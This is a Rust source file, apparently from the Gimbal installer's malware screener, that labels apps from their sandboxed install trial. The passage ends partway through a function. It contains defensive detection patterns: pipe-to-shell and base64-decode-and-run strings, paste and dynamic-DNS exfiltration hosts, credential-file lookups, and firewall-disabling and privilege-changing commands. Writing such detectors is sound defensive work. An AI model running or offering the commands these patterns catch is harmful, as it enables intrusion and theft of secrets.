// SPDX-License-Identifier: GPL-3.0-or-later
//! The screener (M50 Part C, D): what an installer and the app did in
//! their trial, turned into one of three labels with reasons, each with the
//! lines that show it. Fixed checks set the best label allowed; the
//! assistant's view (Part D) can only make it stricter.
//!
//! Never the words "safe", "clean" or "virus-free" (D14): a label says what
//! Gimbal saw, not what the app is.

use crate::netrec::{self, Connection, Phase};
use crate::protected;
use crate::sandbox::Report;
use crate::setuid::{Finding, Verdict, chmods_in_line};
use serde::{Deserialize, Serialize};

/// Worst first: `min` of two labels is the stricter.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum Label {
    Warning,
    Unknown,
    Known,
}

impl Label {
    pub fn title(self) -> &'static str {
        match self {
            Label::Warning => "Warning signs found",
            Label::Unknown => "Not yet known to Gimbal",
            Label::Known => "Known publisher",
        }
    }

    pub fn parse(text: &str) -> Option<Label> {
        match text.trim().to_ascii_lowercase().as_str() {
            "warning" | "warning-signs" | "warning signs found" => Some(Label::Warning),
            "unknown" | "not-yet-known" | "not yet known to gimbal" => Some(Label::Unknown),
            "known" | "known-publisher" | "known publisher" => Some(Label::Known),
            _ => None,
        }
    }
}

/// One reason, in a plain sentence, with the record lines that show it.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Reason {
    pub text: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub evidence: Vec<String>,
    /// The assistant gave it (Part D), not Gimbal's own checks.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub by_assistant: bool,
}

/// How loud a note is.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum Level {
    /// Shown closed: there for whoever looks.
    Info,
    /// Shown, but not a warning sign.
    Notice,
}

/// Something worth saying that isn't a reason: it never changes the label,
/// for better or worse.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Note {
    pub level: Level,
    pub text: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub evidence: Vec<String>,
}

/// The result shown at the top of a review and kept with the app (Part F).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct Screened {
    pub label: Label,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub reasons: Vec<Reason>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub notes: Vec<Note>,
    /// For Known publisher: who ("dl.google.com", "github.com/owner/repo").
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub known_from: Option<String>,
    /// The file's checksum was compared with the one they publish, and it
    /// matched (GitHub releases).
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub matched: bool,
    /// Where the assistant's view came from ("Local AI on this computer",
    /// "Claude (sent to Anthropic)"), when it was asked and answered.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub assistant: Option<String>,
}

impl Screened {
    /// The line under the label (Part E1).
    pub fn line(&self, tried: bool) -> String {
        match self.label {
            Label::Known => format!(
                "Downloaded from {}{}.",
                self.known_from.as_deref().unwrap_or("its publisher"),
                if self.matched {
                    ", and matches what they published"
                } else {
                    ", a publisher Gimbal knows"
                }
            ),
            Label::Unknown if tried => "Gimbal couldn't confirm where this came from. Nothing suspicious was seen in its trial.".into(),
            Label::Unknown => "Gimbal couldn't confirm where this came from. Nothing suspicious was seen in what it checked.".into(),
            Label::Warning if tried => {
                "Gimbal saw things in its trial that malware does.".into()
            }
            Label::Warning => "Gimbal saw things in what it checked that malware does.".into(),
        }
    }
}

/// What kind of install the record is from.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Kind {
    Command,
    Deb,
    AppImage,
    Tar,
    Flake,
    Folder,
}

/// Publishers Gimbal knows (Part C1): the exact hosts of the Store's vendor
/// sources (gimbal-nix's `debUpdates`) and the welcome's own downloads, and
/// GitHub repositories by `owner/name`. Never a whole domain: anyone can
/// put a file on `drive.google.com` or in a `packagecloud.io` repository.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Known {
    /// (host, path it must start with): `("dl.google.com", "/")`,
    /// `("packagecloud.io", "/slacktechnologies/slack/")`.
    pub hosts: Vec<(String, String)>,
    /// `owner/name`, lower case.
    pub github: Vec<String>,
}

/// Hosts that hold many publishers' files, and how many parts of the path
/// name one publisher: `owner/repository` on packagecloud, a bucket on the
/// storage services (Vibe's update feed, M54).
const SHARED_HOSTS: &[(&str, usize)] = &[
    ("packagecloud.io", 2),
    ("storage.googleapis.com", 1),
    ("s3.amazonaws.com", 1),
];

fn path_of(url: &str) -> String {
    let rest = url.split_once("://").map(|(_, r)| r).unwrap_or(url);
    let rest = rest.split(['?', '#']).next().unwrap_or(rest);
    match rest.find('/') {
        Some(i) => rest[i..].to_string(),
        None => "/".into(),
    }
}

impl Known {
    pub fn add_url(&mut self, url: &str) {
        if let Some(repo) = github_repo(url) {
            if !self.github.contains(&repo) {
                self.github.push(repo);
            }
            return;
        }
        let Some(h) = host_of(url) else { return };
        let shared = SHARED_HOSTS.iter().find(|(s, _)| *s == h);
        let prefix = if let Some((_, parts)) = shared {
            let own: Vec<String> = path_of(url)
                .split('/')
                .filter(|p| !p.is_empty())
                .take(*parts)
                .map(String::from)
                .collect();
            if own.len() < *parts {
                return;
            }
            format!("/{}/", own.join("/"))
        } else {
            "/".to_string()
        };
        if !self.hosts.contains(&(h.clone(), prefix.clone())) {
            self.hosts.push((h, prefix));
        }
    }

    /// Whether a link (not GitHub's) is a known publisher's, over HTTPS.
    fn has(&self, url: &str) -> bool {
        let (Some(h), path) = (host_of(url), path_of(url)) else {
            return false;
        };
        url.starts_with("https://")
            && !path.contains("/../")
            && self
                .hosts
                .iter()
                .any(|(k, prefix)| *k == h && path.starts_with(prefix.as_str()))
    }
}

/// One download in the record.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Fetched {
    pub url: String,
    /// It was run: piped into a shell, or saved and then started.
    pub run: bool,
}

/// Everything the checks read, the same for every kind of install.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Input {
    pub kind: Kind,
    /// What it's called, for "is this its own folder".
    pub name: String,
    /// Where it came from: the command's links, the .deb's or AppImage's
    /// link, the flake's or folder's repository.
    pub sources: Vec<String>,
    pub downloads: Vec<Fetched>,
    /// Commands it ran (the trace), or a .deb's maintainer scripts' lines.
    pub ran: Vec<String>,
    /// Lines that change the system (`sudo …`), as typed.
    pub system_lines: Vec<String>,
    /// Files it wrote, home-relative (`.config/autostart/x.desktop`), or a
    /// package's files (absolute: `/usr/bin/x`, `/etc/sudoers.d/x`).
    pub files: Vec<String>,
    /// Lines it added to shell start-up files.
    pub shell_lines: Vec<String>,
    /// Folders and files in the home it looked for (`~/.ssh`).
    pub looked_for: Vec<String>,
    pub connections: Vec<Connection>,
    /// Whether `connections` can be trusted to be complete.
    pub capture_whole: bool,
    /// The end of its output, set by the caller (the report keeps only an
    /// unfinished run's last lines).
    pub output: String,
    /// How many of `ran`'s first lines are maintainer scripts'.
    pub script_lines: usize,
    /// Package files that are setgid only.
    pub setgid: Vec<String>,
    /// Files the package makes setuid, each judged (setuid.rs).
    pub setuid: Vec<Finding>,
    /// A GitHub release asset's SHA-256 matched what GitHub publishes
    /// (Some(true)), didn't (Some(false)), or wasn't checked.
    pub published: Option<bool>,
}

impl Input {
    pub fn new(kind: Kind, name: &str) -> Input {
        Input {
            kind,
            name: name.to_string(),
            sources: Vec::new(),
            downloads: Vec::new(),
            ran: Vec::new(),
            system_lines: Vec::new(),
            files: Vec::new(),
            shell_lines: Vec::new(),
            looked_for: Vec::new(),
            connections: Vec::new(),
            capture_whole: true,
            output: String::new(),
            script_lines: 0,
            setgid: Vec::new(),
            setuid: Vec::new(),
            published: None,
        }
    }

    /// From an install command's (or a folder's) sandbox report.
    pub fn from_report(kind: Kind, name: &str, command: &str, report: &Report) -> Input {
        let mut i = Input::new(kind, name);
        i.sources = crate::command::parse(command).urls;
        i.downloads = report
            .downloads
            .iter()
            .map(|d| Fetched {
                url: d.url.clone(),
                // Printed isn't run: installers print a release list to
                // read its version. A printed script went to a shell.
                run: (d.to == "passed on" && d.capture.trim_start().starts_with("#!"))
                    || executed(&report.ran, d.to.rsplit('/').next().unwrap_or_default()),
            })
            .collect();
        i.ran = report.ran.clone();
        i.system_lines = report.system_lines.clone();
        i.files = report.copy.iter().map(|e| e.path.clone()).collect();
        i.shell_lines = report
            .shell
            .iter()
            .flat_map(|e| e.lines.iter().cloned())
            .collect();
        i.looked_for = report.looked_for.clone();
        i.connections = report.connections.clone();
        i.capture_whole = matches!(report.network, crate::sandbox::Network::Recorded);
        i
    }
}

impl Input {
    /// A `.deb` (Part C2): where it came from, its files (absolute), its
    /// setuid files and its maintainer scripts' lines.
    pub fn from_deb(
        name: &str,
        url: Option<&str>,
        files: &[String],
        setgid: &[String],
        setuid: &[Finding],
        scripts: &[(String, String)],
    ) -> Input {
        let mut i = Input::new(Kind::Deb, name);
        i.sources = url.map(String::from).into_iter().collect();
        i.files = files
            .iter()
            .map(|f| format!("/{}", f.trim_start_matches('/')))
            .collect();
        i.setgid = setgid
            .iter()
            .map(|f| format!("/{}", f.trim_start_matches('/')))
            .collect();
        i.setuid = setuid.to_vec();
        i.ran = crate::deb::script_lines(scripts);
        i.script_lines = i.ran.len();
        i
    }

    /// An AppImage: only where it came from, until its trial.
    pub fn from_link(kind: Kind, name: &str, url: Option<&str>) -> Input {
        let mut i = Input::new(kind, name);
        i.sources = url.map(String::from).into_iter().collect();
        i
    }

    /// Adds what the trial launch saw (Part B5).
    pub fn add_trial(
        &mut self,
        connections: &[Connection],
        ran: &[String],
        new_files: &[String],
        looked_for: &[String],
        whole: bool,
    ) {
        self.looked_for.extend(looked_for.iter().cloned());
        self.connections.extend(connections.iter().cloned());
        self.ran.extend(ran.iter().cloned());
        self.files.extend(new_files.iter().cloned());
        self.capture_whole &= whole;
    }
}

/// Whether a saved download (its file name) was started later.
fn executed(ran: &[String], file: &str) -> bool {
    if file.is_empty() || file == "passed on" {
        return false;
    }
    ran.iter().any(|l| {
        let mut w = l.split_whitespace();
        let first = w.next().unwrap_or_default();
        let base = |x: &str| x.rsplit('/').next().unwrap_or_default().to_string();
        base(first) == file
            || (matches!(
                base(first).as_str(),
                "sh" | "bash" | "dash" | "zsh" | "python" | "python3" | "perl" | "node"
            ) && w.next().is_some_and(|x| base(x) == file))
    })
}

pub fn tail(text: &str, max: usize) -> String {
    let n = text.chars().count();
    text.chars().skip(n.saturating_sub(max)).collect()
}

pub fn host_of(url: &str) -> Option<String> {
    let rest = url.split_once("://").map(|(_, r)| r).unwrap_or(url);
    let host = rest.split(['/', '?', '#']).next()?;
    let host = host.rsplit('@').next()?;
    let host = if host.starts_with('[') {
        host.trim_start_matches('[').split(']').next()?
    } else {
        host.split(':').next()?
    };
    (!host.is_empty()).then(|| host.to_ascii_lowercase())
}

const GITHUB_HOSTS: &[&str] = &[
    "github.com",
    "raw.githubusercontent.com",
    "objects.githubusercontent.com",
    "release-assets.githubusercontent.com",
    "codeload.github.com",
    "api.github.com",
];

/// `owner/name` of a GitHub link, lower case (raw files too).
pub fn github_repo(url: &str) -> Option<String> {
    let host = host_of(url)?;
    if !GITHUB_HOSTS.contains(&host.as_str()) {
        return None;
    }
    let path = url.split_once("://").map(|(_, r)| r).unwrap_or(url);
    let mut parts = path.split(['/', '?', '#']).skip(1);
    if host == "api.github.com" && parts.next() != Some("repos") {
        return None;
    }
    let owner = parts.next().filter(|s| !s.is_empty())?;
    let name = parts.next().filter(|s| !s.is_empty())?;
    let name = name.trim_end_matches(".git");
    Some(format!("{owner}/{name}").to_ascii_lowercase())
}

/// A link to a GitHub release's file.
pub fn is_release_asset(url: &str) -> bool {
    github_repo(url).is_some() && url.contains("/releases/download/")
}

/// Where GitHub publishes a release file's checksum: the release's API
/// address and the file's name, from its download link.
pub fn release_api(url: &str) -> Option<(String, String)> {
    let repo = github_repo(url)?;
    if host_of(url)? != "github.com" {
        return None;
    }
    let path = path_of(url);
    let parts: Vec<&str> = path.split('/').filter(|p| !p.is_empty()).collect();
    match parts.as_slice() {
        [_, _, "releases", "download", tag, file] => Some((
            format!("https://api.github.com/repos/{repo}/releases/tags/{tag}"),
            file.to_string(),
        )),
        [_, _, "releases", "latest", "download", file] => Some((
            format!("https://api.github.com/repos/{repo}/releases/latest"),
            file.to_string(),
        )),
        _ => None,
    }
}

/// A release file's SHA-256 from that answer (GitHub's `digest`), when
/// it publishes one.
pub fn asset_sha256(release: &str, file: &str) -> Option<String> {
    let v: serde_json::Value = serde_json::from_str(release).ok()?;
    let name = file.replace("%2B", "+").replace("%2b", "+");
    v["assets"]
        .as_array()?
        .iter()
        .find(|a| a["name"].as_str() == Some(name.as_str()))?["digest"]
        .as_str()?
        .strip_prefix("sha256:")
        .map(str::to_ascii_lowercase)
}

/// The protected places programs opened, from strace's file lines
/// (`7<app> openat(AT_FDCWD, "/home/me/.ssh/id_rsa", …)`): the path with
/// `~` and the program. Only full paths; `home` is the home's real path.
/// `path`: the run's PATH. Starting any program looks for it in each of
/// its folders, so a file directly in one (`~/.radicle/bin/curl`) doesn't
/// count.
pub fn looked_in(strace: &str, home: &str, path: &str) -> Vec<String> {
    let on_path: Vec<&str> = path.split(':').map(|d| d.trim_end_matches('/')).collect();
    let home = format!("{}/", home.trim_end_matches('/'));
    let mut seen: Vec<&str> = Vec::new();
    let mut out: Vec<String> = Vec::new();
    for l in strace.lines().filter(|l| !l.contains(" connect(")) {
        let program = l
            .split_once('<')
            .and_then(|(_, r)| r.split_once('>'))
            .map(|(p, _)| p)
            .unwrap_or("a program");
        let mut rest = l;
        while let Some(i) = rest.find(&format!("\"{home}")) {
            let path = &rest[i + 1 + home.len()..];
            let path = path.split('"').next().unwrap_or(path);
            let folder = path
                .rsplit_once('/')
                .map_or(home.clone(), |(d, _)| format!("{home}{d}"));
            let full = format!("{home}{path}");
            if let Some(pl) = protected::place_of(path)
                && !ASKED_ABOUT.contains(&pl.path)
                && !NO_KEYS_IN.iter().any(|f| path.starts_with(f))
                // Chromium resolves `~/.ssh` itself (readlink), to keep
                // websites out of it. Asking whether it's there, listing
                // it or opening a file in it does count.
                && !(path == pl.path && l.contains("> readlink"))
                && !on_path.contains(&folder.as_str())
                && !on_path.contains(&full.trim_end_matches('/'))
            {
                // Once per place: a program's own files can't crowd out
                // the next one.
                if !seen.contains(&pl.path) {
                    seen.push(pl.path);
                    out.push(format!("~/{path} (by {program})"));
                }
            }
            rest = &rest[i + 1 + home.len()..];
        }
    }
    out
}

/// The sites an install calls its own: its sources' sites, and GitHub's
/// own hosts when it comes from GitHub.
fn own_sites(input: &Input) -> Vec<String> {
    let mut own: Vec<String> = input
        .sources
        .iter()
        .filter_map(|u| host_of(u))
        .map(|h| netrec::site(&h))
        .collect();
    if input.sources.iter().any(|u| github_repo(u).is_some()) {
        own.extend(GITHUB_HOSTS.iter().map(|h| netrec::site(h)));
    }
    own.sort();
    own.dedup();
    own
}

/// Where installers fetch well-known build tools from (uv, Rust, Node,
/// Python…): running those isn't a sign of anything.
const TOOL_HOSTS: &[&str] = &[
    "astral.sh",
    "sh.rustup.rs",
    "static.rust-lang.org",
    "nodejs.org",
    "registry.npmjs.org",
    "get.pnpm.io",
    "bun.sh",
    "deno.land",
    "www.python.org",
    "bootstrap.pypa.io",
    "go.dev",
    "dl.google.com",
    "install.determinate.systems",
];
const TOOL_REPOS: &[&str] = &[
    "astral-sh",
    "rust-lang",
    "nodejs",
    "nvm-sh",
    "pyenv",
    "denoland",
    "oven-sh",
    "pnpm",
    "indygreg",
];

fn letters(s: &str) -> String {
    s.chars()
        .filter(|c| c.is_ascii_alphanumeric())
        .collect::<String>()
        .to_ascii_lowercase()
}

/// Two names for the same project (`atuin.sh` and `atuinsh/atuin`).
fn same_name(a: &str, b: &str) -> bool {
    let (a, b) = (letters(a), letters(b));
    a.len() >= 3 && b.len() >= 3 && (a.contains(&b) || b.contains(&a))
}

fn is_own(input: &Input, own: &[String], url: &str) -> bool {
    let Some(h) = host_of(url) else {
        return true;
    };
    if let Some(repo) = github_repo(url) {
        let (owner, name) = repo.split_once('/').unwrap_or((&repo, ""));
        if TOOL_REPOS.contains(&owner) {
            return true;
        }
        let from: Vec<String> = input
            .sources
            .iter()
            .filter_map(|s| github_repo(s))
            .collect();
        // From GitHub: its own repository's owner.
        if from.iter().any(|r| r.split('/').next() == Some(owner)) {
            return true;
        }
        // From the project's own site: its repository on GitHub, by name.
        return from.is_empty()
            && std::iter::once(input.name.clone())
                .chain(
                    own.iter()
                        .filter_map(|s| s.split('.').next().map(String::from)),
                )
                .any(|n| same_name(&n, owner) || same_name(&n, name));
    }
    TOOL_HOSTS.contains(&h.as_str()) || own.contains(&netrec::site(&h))
}

const DYNAMIC_DNS: &[&str] = &[
    "duckdns.org",
    "no-ip.com",
    "no-ip.org",
    "noip.com",
    "ddns.net",
    "hopto.org",
    "zapto.org",
    "sytes.net",
    "dynu.net",
    "afraid.org",
    "ngrok.io",
    "ngrok.app",
    "ngrok-free.app",
    "trycloudflare.com",
    "serveo.net",
    "localtunnel.me",
    "loca.lt",
];
const PASTE: &[&str] = &[
    "pastebin.com",
    "paste.ee",
    "hastebin.com",
    "rentry.co",
    "rentry.org",
    "transfer.sh",
    "termbin.com",
    "0x0.st",
    "file.io",
    "paste.rs",
    "dpaste.org",
    "ix.io",
    "bashupload.com",
    "temp.sh",
    "catbox.moe",
];

/// Why a host is odd, in words, if it is.
fn odd_host(host: &str) -> Option<&'static str> {
    let h = host.trim_end_matches('.').to_ascii_lowercase();
    if h.ends_with(".onion") {
        return Some("a Tor hidden service");
    }
    let s = netrec::site(&h);
    if DYNAMIC_DNS.contains(&s.as_str())
        || DYNAMIC_DNS.iter().any(|d| h.ends_with(&format!(".{d}")))
    {
        return Some("a dynamic-address or tunnel service");
    }
    if PASTE.contains(&s.as_str()) {
        return Some("a paste or file-drop site");
    }
    if h == "api.telegram.org" {
        return Some("Telegram's bot service, which malware uses to send what it takes");
    }
    None
}

fn is_address(host: &str) -> bool {
    host.parse::<std::net::IpAddr>().is_ok()
}

/// Runs code it got by decoding or downloading on the spot.
fn hidden_code(line: &str) -> bool {
    let l = line.to_ascii_lowercase();
    let runs = [
        "| sh",
        "|sh",
        "| bash",
        "|bash",
        "| python",
        "|python",
        "| perl",
        "|perl",
        "| sudo sh",
        "| sudo bash",
    ];
    let pipes_to_shell = runs.iter().any(|r| l.contains(r));
    if (l.contains("base64 -d") || l.contains("base64 --decode") || l.contains("xxd -r"))
        && pipes_to_shell
    {
        return true;
    }
    if l.contains("openssl enc -d") && pipes_to_shell {
        return true;
    }
    if l.contains("eval")
        && (l.contains("base64")
            || l.contains("$(curl")
            || l.contains("$(wget")
            || l.contains("`curl")
            || l.contains("`wget"))
    {
        return true;
    }
    if (l.contains("exec(") || l.contains("eval("))
        && (l.contains("b64decode") || l.contains("base64") || l.contains("fromcharcode"))
    {
        return true;
    }
    // A long run of base64 text in one command.
    let mut run = 0usize;
    for c in line.chars() {
        if c.is_ascii_alphanumeric() || c == '+' || c == '/' || c == '=' {
            run += 1;
            if run >= 300 {
                return true;
            }
        } else {
            run = 0;
        }
    }
    false
}

/// A download piped straight into a shell in a line: the link, if any.
fn piped_link(line: &str) -> Option<String> {
    let l = line.to_ascii_lowercase();
    if !(l.contains("curl") || l.contains("wget")) {
        return None;
    }
    let runs = [
        "| sh", "|sh", "| bash", "|bash", "| sudo", "|sudo", "| python", "|python",
    ];
    if !runs.iter().any(|r| l.contains(r)) {
        return None;
    }
    crate::command::parse(line).urls.into_iter().next()
}

const PRIVILEGE: &[(&str, &str)] = &[
    ("chmod u+s", "makes a program run as its owner (setuid)"),
    ("chmod +s", "makes a program run as its owner (setuid)"),
    (
        "chmod g+s",
        "makes a program run with its group's rights (setgid)",
    ),
    ("setcap ", "gives a program special rights (capabilities)"),
    ("/etc/sudoers", "changes who may use sudo"),
    ("sudoers.d", "changes who may use sudo"),
    ("/etc/pam.d", "changes how passwords are checked (PAM)"),
    (
        "ld.so.preload",
        "loads its code into every program (ld.so.preload)",
    ),
    ("insmod ", "loads a kernel module"),
    ("modprobe ", "loads a kernel module"),
    ("dkms ", "builds a kernel module"),
    ("udev/rules.d", "adds device rules (udev)"),
    (
        "polkit-1/rules.d",
        "changes who may do what as administrator (polkit)",
    ),
    (
        "/etc/polkit-1",
        "changes who may do what as administrator (polkit)",
    ),
];

const WEAKENS: &[(&str, &str)] = &[
    ("ufw disable", "turns the firewall off"),
    ("iptables -f", "removes the firewall's rules"),
    ("iptables -p input accept", "opens the firewall"),
    ("nft flush ruleset", "removes the firewall's rules"),
    ("setenforce 0", "turns SELinux off"),
    ("selinux=disabled", "turns SELinux off"),
    ("aa-teardown", "turns AppArmor off"),
    ("aa-disable", "turns AppArmor off for a program"),
    ("stop apparmor", "turns AppArmor off"),
    ("disable apparmor", "turns AppArmor off"),
    ("stop firewalld", "turns the firewall off"),
    ("disable firewalld", "turns the firewall off"),
    ("chattr -i /etc", "unlocks protected system files"),
];

fn chmod_setuid_number(l: &str) -> bool {
    l.split_whitespace()
        .skip_while(|w| *w != "chmod")
        .skip(1)
        .find(|w| !w.starts_with('-'))
        .is_some_and(|m| {
            m.len() == 4 && m.starts_with(['2', '4', '6']) && m.chars().all(|c| c.is_ascii_digit())
        })
}

fn opens_everything(l: &str) -> bool {
    let w: Vec<&str> = l.split_whitespace().collect();
    let Some(i) = w.iter().position(|x| *x == "chmod") else {
        return false;
    };
    let rest = &w[i + 1..];
    rest.iter()
        .any(|m| *m == "777" || *m == "a+rwx" || *m == "0777")
        && rest.iter().any(|p| {
            matches!(
                *p,
                "/" | "/etc" | "/usr" | "/opt" | "/bin" | "/lib" | "/var" | "/sbin"
            ) || p.starts_with("/etc/")
                || p.starts_with("/usr/")
        })
}

/// The shell start-up lines that do more than set a terminal up (M44's
/// reader knows PATH, settings, completions, shortcuts and `init`s): ones
/// it can't read, programs started in the background, and tricks (a
/// `sudo` of its own, code loaded into every program).
fn starts_with_the_shell(lines: &[String]) -> Vec<String> {
    use crate::shell_lines::{Context, Kind as Part, parts};
    let unknown: Vec<String> = parts(lines, &Context::default())
        .into_iter()
        .filter_map(|p| match p.kind {
            Part::Unknown { line } => Some(line),
            Part::Shortcut { name, command }
                if matches!(name.as_str(), "sudo" | "su" | "ssh" | "passwd" | "gpg") =>
            {
                Some(format!("alias {name}={command}"))
            }
            _ => None,
        })
        .collect();
    let mut out: Vec<String> = Vec::new();
    for l in lines {
        let t = l.trim();
        let trick = !t.starts_with('#')
            && ((t.ends_with('&') && !t.ends_with("&&"))
                || t.contains("nohup ")
                || t.contains("setsid ")
                || t.contains("LD_PRELOAD=")
                || t.contains("sudo()"));
        if trick {
            out.push(t.to_string());
        }
    }
    for u in unknown {
        if !out.iter().any(|o| o.contains(&u) || u.contains(o.as_str())) {
            out.push(u);
        }
    }
    out
}

/// Places ordinary tools ask about by themselves (curl and git read
/// `.netrc`, npm its own file): asking whether they're there isn't a sign,
/// naming them in a command that reads them is.
const ASKED_ABOUT: &[&str] = &[
    ".netrc",
    ".npmrc",
    ".pypirc",
    ".docker",
    ".git-credentials",
    ".cargo/credentials.toml",
    ".cargo/credentials",
];

/// Files in a protected place that hold no secret and that ordinary
/// programs open by themselves: curl reads `known_hosts` on every request.
const NO_KEYS_IN: &[&str] = &[".ssh/known_hosts", ".ssh/config"];

/// A shell test (`[ -f x ]`), not a command that reads.
fn only_asks(line: &str) -> bool {
    matches!(
        line.split_whitespace().next().unwrap_or_default(),
        "[" | "[[" | "test"
    )
}

/// It said it sets itself to start at login.
fn says_it_starts(output: &str) -> bool {
    let o = output.to_ascii_lowercase();
    [
        "autostart",
        "start at login",
        "starts at login",
        "on login",
        "at startup",
        "on startup",
        "start automatically",
        "starts automatically",
        "systemd",
        "service",
        "crontab",
        "cron job",
    ]
    .iter()
    .any(|w| o.contains(w))
}

/// A protected place is the app's own when its folder's name is the app's
/// (`.radicle` for Radicle, `.config/discord` for Discord).
fn own_place(input: &Input, place: &protected::Place) -> bool {
    let last = place
        .path
        .rsplit('/')
        .next()
        .unwrap_or(place.path)
        .trim_start_matches('.')
        .trim_end_matches(".json")
        .to_ascii_lowercase();
    if last.len() < 3 {
        return false;
    }
    let name = input.name.to_ascii_lowercase();
    if name.contains(&last) || (!name.is_empty() && last.contains(&name)) {
        return true;
    }
    input.sources.iter().filter_map(|u| host_of(u)).any(|h| {
        netrec::site(&h)
            .split('.')
            .next()
            .is_some_and(|s| s == last)
    })
}

/// The most setuid files named one by one.
const MOST_SETUID: usize = 100;

/// Gimbal's own checks (Part C).
pub fn check(input: &Input, known: &Known) -> Screened {
    let mut reasons: Vec<Reason> = Vec::new();
    let mut add = |text: String, evidence: Vec<String>| {
        if let Some(r) = reasons.iter_mut().find(|r| r.text == text) {
            for e in evidence {
                if r.evidence.len() < 5 && !r.evidence.contains(&e) {
                    r.evidence.push(e);
                }
            }
        } else {
            reasons.push(Reason {
                text,
                evidence: evidence.into_iter().take(5).collect(),
                by_assistant: false,
            });
        }
    };
    let own = own_sites(input);
    let can_tell = !input.sources.is_empty();

    // 1. Runs something downloaded from a host that isn't its own.
    if can_tell {
        for d in input.downloads.iter().filter(|d| d.run) {
            if !is_own(input, &own, &d.url) {
                add(
                    format!(
                        "It ran something it downloaded from {}, which isn't where it came from.",
                        host_of(&d.url).unwrap_or_else(|| d.url.clone())
                    ),
                    vec![d.url.clone()],
                );
            }
        }
        for l in input.ran.iter().chain(&input.system_lines) {
            if let Some(url) = piped_link(l)
                && !is_own(input, &own, &url)
            {
                add(
                    format!(
                        "It ran something it downloaded from {}, which isn't where it came from.",
                        host_of(&url).unwrap_or(url)
                    ),
                    vec![l.clone()],
                );
            }
        }
    }

    // 2. Hidden or packed code.
    for l in input
        .ran
        .iter()
        .chain(&input.system_lines)
        .chain(&input.shell_lines)
    {
        if hidden_code(l) {
            add(
                "It ran code that was hidden: decoded or downloaded on the spot and run without being saved.".into(),
                vec![l.clone()],
            );
        }
    }

    // 3. Looked in the places malware is after.
    let mut named: Vec<(&protected::Place, String)> = Vec::new();
    let ran = input.ran.iter().chain(&input.system_lines);
    for (l, asks) in ran
        .map(|l| (l, only_asks(l)))
        .chain(input.looked_for.iter().map(|l| (l, true)))
    {
        for pl in protected::named_in(l, None) {
            if asks && ASKED_ABOUT.contains(&pl.path) {
                continue;
            }
            if !own_place(input, pl) && !named.iter().any(|(p, _)| p.path == pl.path) {
                named.push((pl, l.clone()));
            }
        }
    }
    for (pl, line) in named {
        add(
            format!("It looked for {} (~/{}).", pl.words, pl.path),
            vec![line],
        );
    }

    // 4. Starts at login without saying so.
    if !says_it_starts(&input.output) {
        let login: Vec<String> = input
            .files
            .iter()
            .filter(|f| {
                let f = f.trim_start_matches('/');
                f.starts_with(".config/autostart/")
                    || f.starts_with(".config/systemd/user/")
                    || f.starts_with(".local/share/systemd/user/")
                    || f.starts_with("etc/xdg/autostart/")
                    || f.starts_with("etc/cron")
            })
            .cloned()
            .collect();
        if !login.is_empty() {
            add(
                "It set itself to start when you log in, without saying so.".into(),
                login,
            );
        }
        let cron: Vec<String> = input
            .ran
            .iter()
            .chain(&input.system_lines)
            .filter(|l| {
                let l = l.to_ascii_lowercase();
                l.starts_with("crontab ")
                    || l.contains("| crontab")
                    || l.contains("systemctl --user enable")
            })
            .cloned()
            .collect();
        if !cron.is_empty() {
            add(
                "It set itself to start on its own (a timer or service), without saying so.".into(),
                cron,
            );
        }
    }
    let shell = starts_with_the_shell(&input.shell_lines);
    if !shell.is_empty() {
        add(
            "It added lines to your shell's start-up that run something each time a terminal opens.".into(),
            shell,
        );
    }

    // 5. Rights and system security.
    for (n, l) in input.ran.iter().chain(&input.system_lines).enumerate() {
        let low = l.to_ascii_lowercase();
        for (pat, what) in PRIVILEGE {
            if low.contains(pat) {
                add(format!("It {what}."), vec![l.clone()]);
            }
        }
        // A maintainer script's setuid files are in `input.setuid`, by file.
        let judged = n < input.script_lines && !chmods_in_line(l).is_empty();
        if chmod_setuid_number(&low) && !judged {
            add(
                "It makes a program run as its owner (setuid).".into(),
                vec![l.clone()],
            );
        }
        for (pat, what) in WEAKENS {
            if low.contains(pat) {
                add(format!("It {what}."), vec![l.clone()]);
            }
        }
        if opens_everything(&low) {
            add(
                "It lets anyone change system folders (chmod 777).".into(),
                vec![l.clone()],
            );
        }
    }
    for f in &input.files {
        let f = format!("/{}", f.trim_start_matches('/'));
        if f.starts_with("/etc/sudoers")
            || f.starts_with("/etc/pam.d/")
            || f == "/etc/ld.so.preload"
        {
            add(
                "It brings files that change who may use sudo or how passwords are checked.".into(),
                vec![f.clone()],
            );
        }
    }
    if !input.setgid.is_empty() {
        add(
            "It brings programs that run as their owner (setuid).".into(),
            input.setgid.clone(),
        );
    }
    let mut notes: Vec<Note> = Vec::new();
    let mut more = 0;
    for f in &input.setuid {
        let level = match f.verdict {
            Verdict::Verified(_) => Level::Info,
            Verdict::Unverified => Level::Notice,
            Verdict::Other => {
                if more < MOST_SETUID {
                    add(f.text(), f.evidence.clone());
                }
                more += 1;
                continue;
            }
        };
        notes.push(Note {
            level,
            text: f.text(),
            evidence: f.evidence.iter().take(5).cloned().collect(),
        });
    }
    if more > MOST_SETUID {
        add(
            format!(
                "Installs {} more programs that start with someone else's privileges.",
                more - MOST_SETUID
            ),
            Vec::new(),
        );
    }

    // 6. Odd hosts.
    for c in &input.connections {
        if let Some(why) = odd_host(&c.host) {
            add(
